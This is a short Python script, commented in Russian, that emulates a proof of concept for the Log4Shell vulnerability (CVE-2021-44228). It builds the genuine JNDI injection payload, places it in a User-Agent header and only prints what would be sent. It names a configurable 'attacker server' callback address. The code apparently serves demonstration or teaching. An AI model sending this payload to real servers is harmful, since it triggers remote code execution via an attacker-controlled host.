import argparse
from urllib.parse import urljoin


def build_log4shell_payload(callback_host: str) -> str:
    """
    Формирует классическую полезную нагрузку Log4Shell.
    Пример: ${jndi:ldap://127.0.0.1:1389/Exploit}
    """
    return "${jndi:ldap://" + callback_host + "/Exploit}"

def main():
    parser = argparse.ArgumentParser(
        description="Эмуляция PoC для CVE-2021-44228 (Log4Shell)"
    )
    parser.add_argument(
        "-t", "--target",
        default="http://127.0.0.1:8080",
        help="Базовый URL условного уязвимого сервера"
    )
    parser.add_argument(
        "-e", "--endpoint",
        default="/api/login",
        help="Уязвимая точка, которая логирует пользовательский ввод"
    )
    parser.add_argument(
        "-c", "--callback",
        default="127.0.0.1:1389",
        help="Адрес «сервера атакующего» для JNDI-запроса (для эмуляции)"
    )
    args = parser.parse_args()

    # 1. Построение вредоносного URL и заголовка
    exploit_url = urljoin(args.target, args.endpoint)
    payload = build_log4shell_payload(args.callback)

    # 2. Вывод информации об эмуляции атаки
    print("[*] CVE-2021-44228 — Log4Shell (JNDI Injection / RCE)")
    print(f"[*] Целевая точка: {exploit_url}")
    print(f"[*] Сформирован заголовок User-Agent с полезной нагрузкой:")
    print(f"    User-Agent: {payload}")
    print(
        "[*] Эмуляция отправки HTTP-запроса.(реальная отправка не выполняется)"
    )

    # 3. Имитация ответа сервера и сообщения об уязвимости
    print("\n[+] Потенциальная уязвимость обнаружена. Ответ сервера:")
    print(
        "(В реальном сценарии сервер инициировал бы JNDI-запрос к указанному адресу.)"
    )
    print(f"    Ожидаемое обратное подключение: {args.callback}")
    print(
        "\n[!]ВНИМАНИЕ:Скрипт является эмуляцией. Реальная атака не производилась."
    )

if __name__ == "__main__":
    main()